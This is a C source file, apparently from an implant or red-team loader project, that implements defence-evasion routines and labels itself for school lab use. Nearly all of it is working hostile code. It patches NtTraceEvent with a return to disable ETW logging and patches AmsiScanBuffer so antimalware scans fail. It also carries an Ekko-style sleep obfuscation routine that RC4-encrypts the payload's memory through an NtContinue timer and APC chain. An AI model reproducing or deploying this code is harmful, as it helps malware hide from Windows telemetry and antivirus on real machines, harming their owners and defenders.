/*
 * evasions.c - ETW/AMSI patches and Ekko-style sleep obfuscation.
 * Generated project; authorized school lab use ONLY.
 *
 * Ekko structure kept close to the public Ekko (Cracked5pider): a timer-0
 * RtlCaptureContext callback snapshots the timer thread, gadget contexts are
 * clones with Rip/arg registers set, RtlCreateTimer timers drive the ROP on
 * one serialized timer thread (WT_EXECUTEINTIMERTHREAD), SystemFunction032
 * RC4-encrypts/decrypts the RX region in place around the sleep.
 */
#include <windows.h>
#include "runtime.h"
#include "config.h"
#include "hashes.h"
#include "strings.h"
#include "syscalls.h"
#include "evasions.h"

/* ------------------------------------------------------------------ */
/* ETW: patch ntdll!NtTraceEvent prologue with a bare ret              */
/* ------------------------------------------------------------------ */
#if DEBUG_OUT
void wf_log_append(const char* s);
#define ETWLOG(s) wf_log_append(s "\r\n")
#else
#define ETWLOG(s)
#endif

void wf_patch_etw(void) {
    typedef BOOL (WINAPI* fn_vp_t)(void*, DWORD, DWORD, DWORD*);
    HMODULE ntdll = wf_find_module(HASH_M_NTDLL_DLL);
    fn_vp_t vp;
    void* p;
    DWORD old = 0;
    ETWLOG("etw:enter");
    if (ntdll == NULL) { ETWLOG("etw:no ntdll"); return; }
    ETWLOG("etw:mod ok");
    p = wf_find_func(ntdll, HASH_NTTRACEEVENT);
    if (p == NULL) { ETWLOG("etw:no func"); return; }
    ETWLOG("etw:func ok");
    vp = (fn_vp_t)wf_kfunc(HASH_VIRTUALPROTECT);
    if (vp == NULL) { ETWLOG("etw:no vp"); return; }
    ETWLOG("etw:vp ok");
    if (!vp(p, 16, PAGE_READWRITE, &old)) { ETWLOG("etw:vp fail"); return; }
    ETWLOG("etw:page rw");
    *(BYTE*)p = 0xC3;           /* ret: x64 caller cleans the stack */
    ETWLOG("etw:patched");
    vp(p, 16, old, &old);
    ETWLOG("etw:done");
}

/* ------------------------------------------------------------------ */
/* AMSI: patch amsi!AmsiScanBuffer to return E_ACCESSDENIED            */
/* ------------------------------------------------------------------ */
void wf_patch_amsi(void) {
    typedef HMODULE (WINAPI* fn_lla_t)(const char*);
    typedef BOOL (WINAPI* fn_vp_t)(void*, DWORD, DWORD, DWORD*);
#if ARCH_X64
    static const BYTE WF_AMSI_PATCH[] = { 0xB8, 0x57, 0x00, 0x07, 0x80, 0xC3 };             /* mov eax,0x80070057; ret */
#endif
    fn_lla_t lla = (fn_lla_t)wf_kfunc(HASH_LOADLIBRARYA);
    fn_vp_t vp = (fn_vp_t)wf_kfunc(HASH_VIRTUALPROTECT);
    HMODULE mod;
    void* p;
    DWORD old = 0;
    ETWLOG("amsi:enter");
    if (lla == NULL || vp == NULL) { ETWLOG("amsi:no kfunc"); return; }
    ETWLOG("amsi:kfunc ok");
    mod = lla(S(S_load_amsi));
    if (mod == NULL) { ETWLOG("amsi:no module"); return; }
    ETWLOG("amsi:loaded");
    p = wf_find_func(mod, HASH_AMSISCANBUFFER);
    if (p == NULL) { ETWLOG("amsi:no func"); return; }
    ETWLOG("amsi:func ok");
    if (!vp(p, (DWORD)sizeof(WF_AMSI_PATCH), PAGE_READWRITE, &old)) { ETWLOG("amsi:vp fail"); return; }
    ETWLOG("amsi:page rw");
    wf_copy(p, WF_AMSI_PATCH, sizeof(WF_AMSI_PATCH));
    ETWLOG("amsi:patched");
    vp(p, (DWORD)sizeof(WF_AMSI_PATCH), old, &old);
    ETWLOG("amsi:done");
}

/* ------------------------------------------------------------------ */
/* Ekko-style sleep obfuscation (x64 only, SLEEP_OBF_SECS > 0)         */
/* ------------------------------------------------------------------ */
#if SLEEP_OBF_SECS > 0 && ARCH_X64

typedef struct { ULONG Length; ULONG MaximumLength; void* Buffer; } WF_USTRING;

static HANDLE wf_ekko_ev1 = NULL;   /* signalled once the region is encrypted */
static HANDLE wf_ekko_ev2 = NULL;   /* signalled by the timer phase (wake-up) */

/* timer0 callback: capture the timer thread's context, then tell the main
   thread the snapshot landed (a fixed sleep here raced on loaded systems) */
static HANDLE wf_ekko_ev3 = NULL;   /* signalled when the context capture landed */
static CONTEXT wf_tbase;            /* captured timer-thread context (base for ROP) */
static void wf_ekko_capture(void* unused) {
    typedef void (WINAPI* fn_rcc_t)(CONTEXT*);
    HMODULE ntdll = wf_find_module(HASH_M_NTDLL_DLL);
    fn_rcc_t rcc = (ntdll != NULL) ? (fn_rcc_t)wf_find_func(ntdll, HASH_RTLCAPTURECONTEXT) : NULL;
    (void)unused;
    if (rcc == NULL) return;
    rcc(&wf_tbase);
    wf_Nx_NtSetEvent(wf_ekko_ev3, NULL);
}
static void wf_ekko_exit_thread(void) {
    typedef void (WINAPI* fn_reut_t)(ULONG);
    HMODULE ntdll = wf_find_module(HASH_M_NTDLL_DLL);
    fn_reut_t f = (ntdll != NULL) ? (fn_reut_t)wf_find_func(ntdll, HASH_RTLEXITUSERTHREAD) : NULL;
    if (f != NULL) {
        f(0);
    }
    wf_delay_ms(0xFFFFFFFFu);   /* fallback: park forever */
    for (;;) { }
}

/*
 * Return-slot sink for the encrypt-phase gadgets running on the main thread.
 * Each alertable wait delivers the next queued user APC; after the timer
 * phase signals ev2 the main thread leaves cleanly.
 */
static void wf_ekko_sink(void) {
    for (;;) {
        wf_Nx_NtSignalAndWaitForSingleObject(wf_ekko_ev1, wf_ekko_ev2, TRUE, NULL);
        wf_ekko_exit_thread();
    }
}

static void wf_ekko_gadget(CONTEXT* c, const CONTEXT* base, void* fn,
                           void* rcx, void* rdx, void* r8, void* r9,
                           BYTE* stk, unsigned stklen, void* retn) {
    wf_copy(c, base, sizeof(CONTEXT));
    c->ContextFlags = CONTEXT_ALL;
    if (stk != NULL) {
        BYTE* top = (BYTE*)((ULONG_PTR)(stk + stklen) & ~(ULONG_PTR)15);
        top -= 0x20;
        *(void**)top = retn;                 /* gadget returns into the sink */
        c->Rsp = (DWORD64)(ULONG_PTR)top;
    } else {
        c->Rsp -= 8;                         /* public-Ekko dispatcher frame */
    }
    c->Rip = (DWORD64)(ULONG_PTR)fn;
    c->Rcx = (DWORD64)(ULONG_PTR)rcx;
    c->Rdx = (DWORD64)(ULONG_PTR)rdx;
    c->R8  = (DWORD64)(ULONG_PTR)r8;
    c->R9  = (DWORD64)(ULONG_PTR)r9;
}

void wf_ekko_sleep(void* base, DWORD len) {
    typedef NTSTATUS (WINAPI* fn_sf032_t)(WF_USTRING*, WF_USTRING*);
    typedef NTSTATUS (WINAPI* fn_crtq_t)(PHANDLE);
    typedef NTSTATUS (WINAPI* fn_crtt_t)(PHANDLE, HANDLE, void*, void*, ULONG, ULONG, ULONG);
    typedef void* (WINAPI* fn_gct_t)(void);
    typedef void (WINAPI* fn_rcc_t)(CONTEXT*);
    typedef void (WINAPI* fn_nse_t)(HANDLE, ULONG*);
    typedef DWORD (WINAPI* fn_gtc_t)(void);
    typedef HMODULE (WINAPI* fn_lla_t)(const char*);

    /* gadget stacks / chain state must outlive wf_ekko_sleep (it never returns) */
    static BYTE wf_stk0[8192];
    static BYTE wf_stk1[8192];
    static BYTE wf_stk2[8192];
    static BYTE wf_keybuf[16];
    static CONTEXT cRW, cEnc, cEvt1, cDec, cRX, cEvt2;
    static WF_USTRING data, key;
    static DWORD wf_oldprot;

    HMODULE ntdll, k32, adv;
    fn_sf032_t sf032;
    fn_crtq_t crtq;
    fn_crtt_t crtt;
    fn_gct_t gct;
    fn_rcc_t rcc;
    fn_nse_t nse;
    void *pVP, *pNtContinue;
    fn_lla_t lla;
    fn_gtc_t gtc;
    HANDLE hQueue = NULL, hT0 = NULL, hT1 = NULL, hT2 = NULL, hT3 = NULL;
    ULONG due;
    unsigned int seed;
    int i;
    NTSTATUS s;

    ntdll = wf_find_module(HASH_M_NTDLL_DLL);
    k32 = wf_find_module(HASH_M_KERNEL32_DLL);
    lla = (fn_lla_t)wf_kfunc(HASH_LOADLIBRARYA);
    adv = (lla != NULL) ? lla(S(S_load_advapi32)) : NULL;
    if (ntdll == NULL || k32 == NULL || adv == NULL) return;

    sf032 = (fn_sf032_t)wf_find_func(adv, HASH_SYSTEMFUNCTION032);
    crtt  = (fn_crtt_t)wf_find_func(ntdll, HASH_RTLCREATETIMER);
    rcc   = (fn_rcc_t)wf_find_func(ntdll, HASH_RTLCAPTURECONTEXT);
    nse   = (fn_nse_t)wf_find_func(ntdll, HASH_NTSETEVENT);
    pNtContinue = wf_find_func(ntdll, HASH_NTCONTINUE);
    pVP = wf_kfunc(HASH_VIRTUALPROTECT);
    gct = (fn_gct_t)wf_kfunc(HASH_GETCURRENTTHREAD);
    crtq = NULL;
#ifdef HASH_RTLCREATETIMERQUEUE
    crtq = (fn_crtq_t)wf_find_func(ntdll, HASH_RTLCREATETIMERQUEUE);
#endif
    if (sf032 == NULL || crtq == NULL || crtt == NULL || rcc == NULL ||
        nse == NULL || pNtContinue == NULL || pVP == NULL || gct == NULL) return;

    s = wf_Nx_NtCreateEvent(&wf_ekko_ev1, EVENT_ALL_ACCESS, NULL, 1 /*SynchronizationEvent*/, 0);
    if (s != 0) return;
    s = wf_Nx_NtCreateEvent(&wf_ekko_ev2, EVENT_ALL_ACCESS, NULL, 1, 0);
    if (s != 0) return;
    s = wf_Nx_NtCreateEvent(&wf_ekko_ev3, EVENT_ALL_ACCESS, NULL, 1, 0);
    if (s != 0) return;
    if (crtq(&hQueue) != 0 || hQueue == NULL) return;

    /* random 16-byte RC4 key (xorshift32 seeded from tick count + addresses) */
    gtc = (fn_gtc_t)wf_kfunc(HASH_GETTICKCOUNT);
    seed = (unsigned int)(ULONG_PTR)base ^ (unsigned int)(ULONG_PTR)&hQueue;
    if (gtc != NULL) seed ^= gtc();
    if (seed == 0) seed = 0x9E3779B9u;
    for (i = 0; i < 16; i++) {
        seed ^= seed << 13; seed ^= seed >> 17; seed ^= seed << 5;
        wf_keybuf[i] = (BYTE)(seed & 0xFFu);
    }

    data.Length = (ULONG)len; data.MaximumLength = (ULONG)len; data.Buffer = base;
    key.Length = 16; key.MaximumLength = 16; key.Buffer = wf_keybuf;

    /* timer 0: capture the timer thread's context as the decrypt-phase base */
    if (crtt(&hT0, hQueue, (void*)wf_ekko_capture, NULL, 0, 0, WT_EXECUTEINTIMERTHREAD) != 0) return;
    /* wait (max ~2s) for the capture to land; skip sleep-obf safely if not */
    {
        int tries;
        NTSTATUS ws = (NTSTATUS)0x102;   /* STATUS_TIMEOUT */
        for (tries = 0; tries < 20 && ws == (NTSTATUS)0x102; tries++) {
            LARGE_INTEGER t;
            t.QuadPart = -100000;        /* 10 ms, relative */
            ws = wf_Nx_NtSignalAndWaitForSingleObject(wf_ekko_ev1, wf_ekko_ev3, TRUE, &t);
        }
        if (ws != 0) { ETWLOG("ekko:capture timeout"); return; }
    }
    ETWLOG("ekko:captured");

    /* encrypt phase on the main thread: VP(RW) -> encrypt -> signal ev1 */
    {
        CONTEXT self;
        rcc(&self);
        wf_ekko_gadget(&cRW,   &self, pVP, base, (void*)(ULONG_PTR)len,
                       (void*)(ULONG_PTR)PAGE_READWRITE, &wf_oldprot,
                       wf_stk0, sizeof(wf_stk0), (void*)wf_ekko_sink);
        wf_ekko_gadget(&cEnc,  &self, (void*)sf032, &data, &key, NULL, NULL,
                       wf_stk1, sizeof(wf_stk1), (void*)wf_ekko_sink);
        wf_ekko_gadget(&cEvt1, &self, (void*)nse, wf_ekko_ev1, NULL, NULL, NULL,
                       wf_stk2, sizeof(wf_stk2), (void*)wf_ekko_sink);
    }

    /* decrypt phase on the serialized timer thread after SLEEP_OBF_SECS */
    due = (ULONG)SLEEP_OBF_SECS * 1000UL;
    wf_ekko_gadget(&cDec,  &wf_tbase, (void*)sf032, &data, &key, NULL, NULL, NULL, 0, NULL);
    wf_ekko_gadget(&cRX,   &wf_tbase, pVP, base, (void*)(ULONG_PTR)len,
                   (void*)(ULONG_PTR)PAGE_EXECUTE_READ, &wf_oldprot, NULL, 0, NULL);
    wf_ekko_gadget(&cEvt2, &wf_tbase, (void*)nse, wf_ekko_ev2, NULL, NULL, NULL, NULL, 0, NULL);

    /* queue the encrypt-phase user APCs (delivered by the alertable wait) */
    wf_Nx_NtQueueApcThread(gct(), pNtContinue, &cRW,   NULL, NULL);
    wf_Nx_NtQueueApcThread(gct(), pNtContinue, &cEnc,  NULL, NULL);
    wf_Nx_NtQueueApcThread(gct(), pNtContinue, &cEvt1, NULL, NULL);

    /* decrypt -> RX -> signal ev2, staggered and serialized on one timer thread */
    crtt(&hT1, hQueue, pNtContinue, &cDec,  due,          0, WT_EXECUTEINTIMERTHREAD);
    crtt(&hT2, hQueue, pNtContinue, &cRX,   due + 150UL,  0, WT_EXECUTEINTIMERTHREAD);
    crtt(&hT3, hQueue, pNtContinue, &cEvt2, due + 300UL,  0, WT_EXECUTEINTIMERTHREAD);

    /* park alertably: the queued APCs fire, then we wait until ev2 */
    wf_Nx_NtSignalAndWaitForSingleObject(wf_ekko_ev1, wf_ekko_ev2, TRUE, NULL);
    wf_ekko_exit_thread();   /* original context was consumed by the APC chain */
}

#else

void wf_ekko_sleep(void* base, DWORD len) {
    (void)base;
    (void)len;
}

#endif
